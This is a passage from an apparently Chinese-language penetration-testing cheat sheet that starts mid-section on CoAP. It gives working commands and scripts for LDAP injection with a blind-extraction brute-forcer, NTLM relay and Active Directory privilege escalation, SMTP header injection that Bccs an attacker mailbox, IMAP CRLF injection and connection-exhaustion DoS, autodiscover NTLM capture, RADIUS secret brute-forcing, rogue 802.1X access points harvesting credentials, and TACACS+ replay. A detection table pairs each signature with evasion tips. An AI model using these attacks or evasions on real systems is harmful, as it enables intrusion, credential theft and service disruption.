coap-client -m put -e 'admin' coap://target/config/ssid; coap-client -m put -e '1' coap://target/actuators/relay   # 写操作
coap-client -m post -f body.cbor coap://target/ota; coap-client -m get -b 64 coap://target/firmware               # 上传 / block-wise
for p in config status info admin debug metrics ota users; do echo "== $p"; coap-client -m get -B 3 coap://target/$p 2>&1 | head -3; done
coap-client -m get -N coap://target/; coap-client -m get -u user -k secret coaps://target:5684/secret         # NON / DTLS-PSK
```
**工具**：`coap-client`（libcoap）、`aiocoap-client`、`nmap -sU -p5683 --script coap-resources` ｜ **判据**：`.well-known/core` 返回 `</sensors/temp>;rt="temperature"` 列表 = 资源可枚举；`2.04 Changed`/`2.01 Created` = 可写；`4.01`/`4.04` 差异用于逐路径定位；`coaps` 无凭据握手成功 = DTLS 配置松。

### 22. 工具汇总

```bash
pip3 install paho-mqtt; git clone https://github.com/akamai-threat-research/mqtt-pwn && cd mqtt-pwn && pip3 install -r requirements.txt
apt install amqp-tools mosquitto-clients libcoap3-bin; nmap -sU -p5683 --script coap-resources --script-args "coap-resources.timeout=3" target
```
***
## 六、LDAP

过滤器语法就是攻击面：`(&(uid=INPUT)(objectClass=person))`，输入里未转义的 `*`、`(`、`)`、`|`、`\` 都改语法树。

### 23. LDAP 注入：8 种变体 + 盲注

| # | 输入 | 展开后的过滤器 | 效果 |
|---|------|----------------|------|
| 1 | `*` | `(&(uid=*)(objectClass=person))` | 全量返回，登录绕过第一步 |
| 2 | `*)(uid=*` | `(&(uid=*)(uid=*)(objectClass=person))` | 恒真，尾部条件被挤成并列 |
| 3 | `admin)(&)` | `(&(uid=admin)(&))(objectClass=person))` | 提前闭合，尾部变噪音 |
| 4 | `admin))(|(uid=*` | `(&(uid=admin))(|(uid=*)(objectClass=person))` | 并集，admin 或任意用户 |
| 5 | `*)(|(objectClass=*` | `(&(uid=*)(|(objectClass=*)(objectClass=person))` | 扩大对象类，越过 person 限定 |
| 6 | `\2a` / `%2a` | `(&(uid=\2a)(objectClass=person))` | 反转义：只做一次转义时通配生效 |
| 7 | `admin)(&(userPassword=*` | `(&(uid=admin)(&(userPassword=*))(objectClass=person))` | 布尔盲注真分支 |
| 8 | `admin)(&(userPassword=zzz` | `(&(uid=admin)(&(userPassword=zzz))(objectClass=person))` | 布尔盲注假分支（对照） |

```bash
curl -s 'https://target/login' -d 'user=*)(uid=*&pass=x' -D - | head -20; curl -s 'https://target/login' --data-urlencode 'user=admin)(&)' --data 'pass=x'
ldapsearch -x -H ldap://target -b 'dc=x,dc=com' '(&(uid=*)(uid=*)(objectClass=person))' dn | head
python3 -c "
import requests
def hit(p):
    r=requests.post('https://target/login',data={'user':p,'pass':'x'},timeout=5)
    return 'Welcome' in r.text or r.status_code in (301,302)
u=''
for _ in range(40):
    for c in 'abcdefghijklmnopqrstuvwxyz0123456789_-':
        if hit(u+c+'*)(&'): u+=c; print(u); break"      # 盲注逐字符, 成功标志与闭合按实际过滤器调整
```
时间盲：LDAP 没有 `SLEEP`，靠无索引全子树扫描加通配放大——`(|(cn=*a*)(cn=*b*)(cn=*c*)...)` 让后端每次命中都做子串扫描，真假分支差 100 ms 到数秒；未开 paged search 限制时可用，20 次取中位数做基线。
**工具**：`curl`、`ldapsearch`（语法自测）、Burp Intruder（字符集爆破）｜ **判据**：`200`/`302` 加用户信息回显 = 登录绕过；`ldapsearch` 用构造的过滤器返回全量 dn = 语法成立；真假分支响应时间比 > 10× 且稳定 = 时间盲可用；WAF 只查 `' or 1=1` 时 `*)(uid=*` 直接穿过。

### 24. 匿名绑定与信息泄露

```bash
ldapsearch -x -H ldap://target:389 -s base -b '' '(objectClass=*)' namingContexts defaultNamingContext supportedControl
ldapsearch -x -H ldap://target:389 -b 'dc=x,dc=com' -s sub '(objectClass=*)' dn | head -50
ldapsearch -x -H ldap://target:389 -b 'dc=x,dc=com' '(objectClass=user)' sAMAccountName description memberOf
ldapsearch -x -H ldap://target:389 -b 'dc=x,dc=com' '(&(objectClass=person)(userPassword=*))' dn userPassword
ldapsearch -x -Z -H ldap://target -b 'dc=x,dc=com' '(objectClass=*)'; ldapsearch -x -H ldaps://target:636 -b 'dc=x,dc=com' '(objectClass=*)'
ldapdomaindump -u 'CORP\guest' -p '' ldap://dc.corp.local -o ./dump; ldapdomaindump -u '' -p '' ldap://dc.corp.local --authtype SIMPLE -o ./dump
```
**工具**：`ldapsearch`、`ldapdomaindump` ｜ **判据**：`namingContexts` 回显 = RootDSE 匿名可读；`numEntries` 上千 = 目录可匿名遍历；`supportedControl` 含 `1.2.840.113556.1.4.319`（分页）可分批拉全量；`Invalid credentials (49)` 与 `(48)` 的差异判断账号存在；`userPassword` 出值 = 老式可读属性，直接拿去撞。

### 25. LDAP 中继（引用 internal-protocol 卡）

三条前提：目标未开 LDAP signing、未开 channel binding、当前机器账号在目录里有可写 ACL（默认 `Domain Computers` 对自身 `dNSHostName` 可写）。

```bash
impacket-ntlmrelayx -t ldap://dc.corp.local -smb2support --escalate-user lowpriv
impacket-ntlmrelayx -t ldaps://dc.corp.local -smb2support --add-computer EVILPC; impacket-ntlmrelayx -t ldap://dc.corp.local -smb2support -c 'whoami /all'
nxc ldap dc.corp.local -u user -p pass -M ldap-checker     # signing / channel binding 状态
```
**工具**：`impacket-ntlmrelayx`、`nxc` ｜ 完整链（触发源、RBCD 组合、Kerberos 接力）在 `../internal-protocol/INTERNAL-PROTOCOL-ATTACKS.md`。**判据**：relay 端打印 `Authenticated to ldap://...` 并成功建对象 = 通道打通；`ldap-checker` 报 `LDAP signing: None` 加 `Channel binding: Never` = 前提齐备；`signing: Required` 则改打 LDAPS 或跨协议组合。

### 26. ADIDNS 与 LDAP 写权限（引用 internal-protocol 卡）

四个可写属性就是四条提权路：`dNSHostName`（ADIDNS 抢注 → 中间人）、`msDS-KeyCredentialLink`（Shadow Credentials → 拿 TGT）、`msDS-AllowedToActOnBehalfOfOtherIdentity`（RBCD → 冒充任意用户）、`servicePrincipalName`（Kerberoast → 离线破 RC4 票据）。

```bash
python3 dnstool.py -u 'CORP\lowpriv' -p 'pass' -r evil -d 10.13.37.9 -a add dc.corp.local
bloodyAD --host dc.corp.local -d corp.local -u lowpriv -p pass add dnsRecord evil 10.13.37.9
bloodyAD --host dc.corp.local -d corp.local -u lowpriv -p pass set object VICTIM msDS-AllowedToActOnBehalfOfOtherIdentity 'O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-...-1105)'
certipy shadow auto -u lowpriv@corp.local -p pass -account VICTIM -dc-ip 10.0.0.10; bloodyAD --host dc.corp.local -d corp.local -u lowpriv -p pass get writable
```
**工具**：`dnstool.py`、`bloodyAD`、`certipy` ｜ **判据**：`add dnsRecord` 成功且 `nslookup evil.corp.local` 解析到植入 IP = 记录生效；`get writable` 列出目标对象可写属性 = 有 ACL 缺口；`certipy shadow` 拿到 NT hash = 链路走通。细节与组合技在 `../internal-protocol/INTERNAL-PROTOCOL-ATTACKS.md`。

### 27. 工具（ldapsearch / ldapdomaindump / JXplorer）

```bash
ldapwhoami -x -H ldap://target -D 'cn=admin,dc=x' -w pass; windapsearch.py -d corp.local -u user -p pass --da
nxc ldap dc.corp.local -u user -p pass --users --groups --pass-pol
ldapsearch -x -H ldap://target -b 'dc=x,dc=com' '(objectClass=group)' cn member | head -60; ldapdomaindump -u 'CORP\user' -p 'pass' ldap://dc.corp.local -o dump/
```
JXplorer：GUI 连 `ldap://target:389`，绑定方式选 `Anonymous`，展开 DIT 后 `Export > LDIF` 一把导出；批量仍用 `ldapdomaindump`。**判据**：能展开 `dc=com` 子树、`description`/`userPassword` 有值 = 匿名读权限过宽；`ldapwhoami` 回 `dn:...` = 凭据有效。
***
## 七、SMTP / IMAP / POP3

价值在三处：账号枚举、头部注入、客户端配置回传。

### 28. SMTP 注入

```bash
# 头部注入: Bcc 密送, 绕收件人白名单与发件域校验
printf 'EHLO x\r\nMAIL FROM:<a@b>\r\nRCPT TO:<victim@target>\r\nDATA\r\nSubject: hi\r\nBcc: attacker@evil\r\n\r\nbody\r\n.\r\nQUIT\r\n' | nc -w 5 target 25
smtp-user-enum -M RCPT -U users.txt -t target -p 25; smtp-user-enum -M VRFY -U users.txt -t target
nmap -p25 --script smtp-enum-users,smtp-open-relay,smtp-commands target
swaks --to victim@target --from 'a@b' --server target --header 'Subject: t' --body 'x'; swaks --to victim@target --from 'a@b' --server target --data smtp_inject.txt
curl -s 'https://target/webmail/send' --data-urlencode 'from=a@b%0d%0aBcc:victim@target' --data 'to=x@y&subj=t&body=b' -D -
```
`smtp_inject.txt` 就是一份完整 DATA 段，`Bcc` 写在 `Subject` 之后；服务器对 DATA 段头字段基本不做内容校验，多数连 `From` 与认证账号是否一致都不查。
**工具**：`nc`/`socat`、`swaks`、`smtp-user-enum`、`nmap` NSE ｜ **判据**：RCPT 回 `250 2.1.5 Ok` = 账号存在（`550 5.1.1` 不存在）；`354 End data with <CR><LF>.<CR><LF>` 后注入的 `Bcc` 被接受 = 头注入成立；`smtp-open-relay` 报 open relay = 可外部中继；`attacker@evil` 收到信 = 闭环。

### 29. IMAP 的 IDLE 与命令注入

IMAP 是行协议：标签 + 命令 + CRLF；注入点在登录与搜索字段，塞 `\r\n` 提前插入命令，`IDLE` 是服务端推送通道，可实时监听新邮件，也可占满连接数。

```bash
openssl s_client -connect target:993 -quiet
a1 LOGIN user pass; a2 SELECT INBOX; a3 IDLE
# 服务端推 * 1 EXISTS, 用 a4 DONE 收尾
a1 LOGIN "user\r\na2 SELECT INBOX" pass; a2 SEARCH FROM "x\r\na3 STORE 1 +FLAGS (\Deleted)"
curl -s --url 'imaps://target:993/INBOX' --user 'user:pass' | head; curl -s --url 'imaps://target:993/INBOX;UID=1' --user 'user:pass'
nmap -p143,993 --script imap-brute,imap-capabilities target
```
IDLE DoS：单 IP 并发 500 条 `IDLE` 占满 `mail_max_userip_connections`，正常客户端被 `NO [UNAVAILABLE] Too many simultaneous connections` 拒。
**工具**：`openssl s_client`、`curl`（imap/imaps scheme）、`nmap` NSE ｜ **判据**：`* CAPABILITY IMAP4rev1 IDLE` = IDLE 可用；注入后回 `a2 OK SELECT completed` = CRLF 未过滤；IDLE 中收到 `* 1 EXISTS` = 实时通道可做社工触发（配 `edge-social` 的钓鱼时机）；`NO [UNAVAILABLE]` 连片 = 连接池被打满。

### 30. 邮件客户端配置泄露（autodiscover 凭据回传，引用 edge-social）

Outlook 启动第一件事是打 autodiscover 拿 EWS/OAB 地址，请求带当前用户凭据（NTLM 或 Basic）；两条路——①查内网 autodiscover 拿内部拓扑；②把 `autodiscover.<domain>` 解析到攻击者（DNS 抢注、`autodiscover.evil.com` 加有效证书、内网 MITM），客户端把 NTLM 送到攻击者手上。

```bash
printf '<?xml version="1.0" encoding="utf-8"?><Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/outlook/requestschema/2006"><Request><EMailAddress>user@target</EMailAddress><AcceptableResponseSchema>http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a</AcceptableResponseSchema></Request></Autodiscover>' > ad.xml
curl -sS -k -X POST 'https://autodiscover.target/autodiscover/autodiscover.xml' -H 'Content-Type: text/xml' -H 'User-Agent: Microsoft Office/16.0' --data-binary @ad.xml
responder -I eth0 -wv              # 攻击侧接收, 抓 NTLM
```
**工具**：`curl`、`responder`、`mitm6`（IPv6 抢 DNS）、`ntlmrelayx`（把回传的 NTLM 中继到 LDAP/SMB）｜ **判据**：XML 响应里 `EwsUrl`/`OABUrl`/`InternalHostname` 暴露内网 FQDN；`401` 加 `WWW-Authenticate: NTLM` = 可中继、可离线破 NetNTLM；客户端接受 `https://autodiscover.evil/` = 凭据回传闭环。投递侧话术与客户端行为差异见 `../edge-social/`。
***
## 八、RADIUS / TACACS+ / 802.1X

共同弱点：认证报文自带可离线计算的凭据，抓到包就能在本地慢慢破。

### 31. RADIUS：User-Password 弱加密与 Shared Secret 爆破

RFC 2865 的 `User-Password` 是链式 XOR：`C1 = MD5(secret + RequestAuthenticator) XOR P1`，`Ci = MD5(secret + Ci-1) XOR Pi`，每块 16 字节；拿到 shared secret 与请求 authenticator 就能还原明文，拿到一对明文/密文就能用字典枚举 secret（校验 `Response Authenticator` 或 `Message-Authenticator`）。

```bash
tcpdump -i eth0 -s0 -w radius.pcap 'udp port 1812 or udp port 1645'; radsniff -i eth0 -w radius.pcap
echo 'User-Name=admin,User-Password=test' | radclient -x target:1812 auth 'secret'      # 有响应即 secret 正确
echo 'User-Name=admin,CHAP-Password=0x...,CHAP-Challenge=0x...' | radclient -x target:1812 auth 'secret'
while read -r S; do R=$(echo 'User-Name=x,User-Password=x' | radclient -r 1 -t 1 -x target:1812 auth "$S" 2>&1); echo "$R" | grep -q 'Received response' && { echo "[+] shared secret = $S"; break; }; done < secrets.txt
python3 -c "
import hashlib
def dec(secret,auth,enc):
    out,prev=b'',auth
    for i in range(0,len(enc),16):
        m=hashlib.md5(secret+prev).digest(); blk=enc[i:i+16]
        out+=bytes(a^b for a,b in zip(blk,m)); prev=blk
    return out.rstrip(b'\x00')"      # 已知 secret + authenticator 还原 User-Password
```
**工具**：`radclient`/`radsniff`（freeradius-utils）、`tcpdump`、`hashcat`（`CHAP-Password` 破 MD5）、`asleap` ｜ **判据**：`radclient` 收到 `Access-Accept`（code 2）= secret 正确；解密出可打印明文 = 用户口令；包内无 `Message-Authenticator` = 无完整性校验，可离线重放、可伪造 `Access-Accept`；`Access-Reject` 连片且源 IP 固定 = 爆破特征。

### 32. 802.1X：EAP 降级 + 伪造 AP 抓 MSCHAPv2

客户端在配置允许的方法集内自动降级；伪造 AP 只提供 `EAP-MD5`/`GTC`/`LEAP`（GTC 直接给明文口令），或提供 PEAP 内层 MSCHAPv2 抓 challenge/response 离线破。

```bash
git clone https://github.com/sensepost/hostapd-mana && cd hostapd-mana/hostapd && make
printf 'interface=wlan0\ndriver=nl80211\nssid=CORP-WIFI\nhw_mode=g\nchannel=6\nwpa=2\nwpa_key_mgmt=WPA-EAP\nwpa_pairwise=CCMP\nieee8021x=1\neap_server=1\neap_user_file=wpe.eap_user\nca_cert=/etc/hostapd/ca.pem\nserver_cert=/etc/hostapd/server.pem\nprivate_key=/etc/hostapd/server.key\n' > wpe.conf
printf '* PEAP,TTLS,TLS,MD5,GTC,LEAP\n"t" TTLS-PAP,TTLS-MSCHAPV2,MSCHAPV2,MD5,GTC "test"\n' > wpe.eap_user
hostapd-mana wpe.conf -s            # 或 sudo hostapd-wpe wpe.conf
asleap -C 00:11:22:33:44:55:66:77 -R 00:aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77:88 -W rockyou.txt; hashcat -m 5500 netntlm.txt rockyou.txt
./eaphammer -i wlan0 --essid CORP-WIFI --auth wpa-eap --creds --negotiate balance
```
**工具**：`hostapd-mana`/`hostapd-wpe`、`eaphammer`、`asleap`、`hashcat -m 5500` ｜ **判据**：日志落地 `MSCHAPv2 challenge/response` = 客户端接受伪造 AP；出现明文 `GTC password` = 直接拿到口令；客户端配置 `Use Windows credentials` 时自动回 MSCHAPv2，NetNTLM 可离线破；连上后拿到 DHCP 租约 = 二层准入被绕过。

### 33. TACACS+ 的明文（老版本）

老 TACACS（无 `+`）是 UDP 49 明文；TACACS+ 用 `MD5(seq + key + body)` 的 pad 做 XOR 混淆，`key` 为空时 body 全明文——用户名、密码、执行命令一条不落进抓包；也没有 `Message-Authenticator` 类签名，单包可重放。包结构：1 B version（`0xc0` 老 TACACS / `0xc1` TACACS+）、1 B type（`0x01` AUTHEN / `0x02` AUTHOR / `0x03` ACCT）、1 B seq、1 B flags（`0x01` unencrypted）、4 B session id、4 B length。

```bash
tcpdump -i eth0 -s0 -A 'tcp port 49' | grep -aE 'username|password|cmd|enable'
nmap -p49 -sV --script=banner target
python3 -c "
from tacacs_plus.client import TACACSClient
c=TACACSClient('target',49,'secret',timeout=10); print(c.authenticate('admin','admin'))
print(c.authorize('admin',arguments=[('service','shell'),('cmd','show run')]))"
```
**工具**：`tcpdump`、`tacacs_plus`（Python 客户端）、`nmap -p49 -sV` ｜ **判据**：`tcpdump -A` 出现 `username=admin` 明文 = key 空或老版本；`authenticate` 返回 True = 凭据可用；`authorize` 回 `PASS` 且 `cmd=show run` 通过 = 命令级控制可绕；flags 位 `0x01` 置位 = 明文包，可改 `cmd` 字段重放。
***
## 九、检测对照

| 攻击 | IDS / 日志特征 | 规避 |
|------|----------------|------|
| HTTP/2（Rapid Reset / HPACK / 走私 / 流占坑） | `RST_STREAM`/请求数 > 30%；`http2.rx_reset` 陡增；单请求 header > 64 KB；前端一条后端两条同 URI；`REFUSED_STREAM` 上升且活跃流贴 `MAX_CONCURRENT_STREAMS` | 每连接压到 300 流内混真实 GET；header 压到 60 KB 以下；用 absolute-form `:path`；每流 200 帧换流、多 IP 分摊 |
| QUIC 0-RTT 重放 | 同票据/jti 多次 POST；`0rtt_rejected` 计数；Zeek `quic` 只有连接级事件 | 每次换 SNI 与 CDN 边缘节点，票据按节点取 |
| QUIC 迁移劫持 | 同 DCID 出现在两个源 IP；`PATH_CHALLENGE` 频次异常；NAT rebinding 告警 | 用同 AS 另一前缀，IPv6 临时地址更自然 |
| gRPC 反射枚举 | `ServerReflection` 调用加大量 `list`/`describe`；`grpc-status=12` 扫描特征 | 先打 `Health/Check` 探活，单点 `describe`，换 UA |
| gRPC-Web 跨站 | `Origin` 与 `Host` 不同域加 `x-grpc-web` 加 cookie；预检 200 且 `Allow-Origin` 反射 | 用同注册域子域做 Origin，走 80/443 |
| CSWSH | `101` 后 `Origin` 不在白名单；首帧即敏感 op；同账号短时多 IP 建连 | 先 `op:subscribe` 热身，再切敏感操作 |
| ws 大帧/无限帧 | 单帧 > 1 MB；单连接未完成消息 > 10 MB；`1009` 上升 | 分片 64 KB、FIN 间隔 200 ms、控制在 5 MB 内 |
| MQTT 泛订阅 / reason 侧信道 | `SUBSCRIBE #`/`$SYS/#`；单 IP 订阅主题 > 100；大量 `PUBACK 0x10` | 拆成 `devices/+/state` 分批，限速 5 pkt/s，混入已知主题 |
| AMQP guest / 队列投毒 | 5672 上非 127.0.0.1 源的 `guest` 认证；`content-type: application/x-python-serialize` 进队列 | 跳板机做 localhost 转发；换 routing key 走 topic exchange |
| CoAP 枚举 | UDP 5683 大量 `4.04`；`.well-known/core` 请求；单 IP 速率高 | NON 消息加 300 ms 间隔，避开确认重传特征 |
| LDAP（注入 / 匿名遍历 / 中继） | 过滤器出现未转义 `)(`、`|(`、`*`，`49` 错误率上升；RootDSE `namingContexts` 读取、匿名 bind 成功；目标突然出现机器账号、`ldap-checker` 报 signing None | `\2a`/`\28` 编码加随机间隔；只查一次 `objectClass=*` 拉全量；用已有机器账号做载体、挑业务高峰 |
| SMTP 头注入 / RCPT 枚举 | DATA 段出现与表单输入同 IP 的 `Bcc:`/`Content-Type:`；RCPT 大量 `550` | 单连接少 RCPT，混 `VRFY` 噪音，FROM 用真实域 |
| IMAP IDLE 滥用 | 单 IP 并发 IDLE > 50；`max connections` 告警；`NO [UNAVAILABLE]` 集中 | 多出口 IP，每条 IDLE 30 分钟轮换 |
| autodiscover 回传 | 内网主机向外域 `autodiscover.*` 发 443 加 NTLM；DNS 查询非企业域 | 有效证书的子域，配 `mitm6` 走 IPv6 优先 |
| RADIUS 爆破 / 802.1X 伪造 AP | 1812 `Access-Reject` 连片、`Message-Authenticator` 缺失；同 SSID 两个 BSSID、EAP 降级到 MD5/GTC | 1 req/s 慢速换源 IP；复制真实 BSSID 列表，同信道同功率，先 deauth 引导 |
| TACACS+ 明文 | TCP 49 抓包可见 `username=`；单包重放；flags `0x01` | 走管理网段镜像口，避开带外管理审计 |
***
## 十、相邻卡分工与端口速查

| 场景 | 本卡（协议层） | 相邻卡（应用/横向层） |
|------|----------------|------------------------|
| CL/TE 解析差异 | h2 → v1.1 翻译层、h2c 升级 | `web-advanced`：v1.1 的 CL.TE/TE.CL/TE.TE 原始报文 |
| 内网认证协议 | RADIUS/TACACS+/802.1X 报文构造 | `internal-protocol`：Kerberos、NTLM 中继、SMB 横向 |
| LDAP | 过滤器注入、匿名遍历、属性写 | `internal-protocol`：LDAP 中继、ADIDNS、RBCD、Shadow Credentials |
| 邮件 | SMTP/IMAP 命令与头注入 | `edge-social`：autodiscover 回传、钓鱼话术、客户端行为 |
| 消息总线 | MQTT/AMQP/CoAP 泛订阅与投毒 | `ot-ics`：Modbus/DNP3/S7 的工控语义层 |
| 传输隐蔽 | QUIC/UDP 443 绕过明文规则 | `c2-covert`：DNS/ICMP/域前置等 C2 通道 |

| 端口 | 协议 | 一键探活 |
|------|------|----------|
| 80/443 | v1.1、h2、h2c | `h2spec -h target -p 443 -t -k -o 2` |
| 443/udp | HTTP/3、QUIC | `curl --http3 -sS -o /dev/null -w '%{http_code}\n' https://target/` |
| 50051 / 8080 | gRPC / gRPC-Web | `grpcurl -plaintext target:50051 list` |
| 3000/8000 | WebSocket | `websocat -v -H='Origin: https://evil.example' ws://target:8000/ws` |
| 1883/8883 | MQTT / MQTT over TLS | `mosquitto_sub -h target -t '#' -v -d` |
| 5672/15672 | AMQP / RabbitMQ 管理 | `curl -s -u guest:guest http://target:15672/api/overview` |
| 5683/5684 | CoAP / CoAP over DTLS | `coap-client -m get coap://target/.well-known/core` |
| 389/636/3268 | LDAP / LDAPS / GC | `ldapsearch -x -H ldap://target -s base -b '' '(objectClass=*)' namingContexts` |
| 25/465/587 | SMTP / SMTPS / submission | `nmap -p25 --script smtp-open-relay,smtp-enum-users target` |
| 143/993、110/995 | IMAP / IMAPS、POP3 / POP3S | `openssl s_client -connect target:993 -quiet` |
| 1812/1813/1645、49 | RADIUS auth/acct、TACACS+ | `radclient -x target:1812 auth secret` |

收尾三条硬指标：① 每条手法的 `:path`/主题/过滤器换成目标真实业务值再打；② 每个判据先用合法流量跑一遍基线，再对比攻击窗口；③ 交付按协议分组给"构造 + 工具 + 判据"三列，照本卡结构抄。
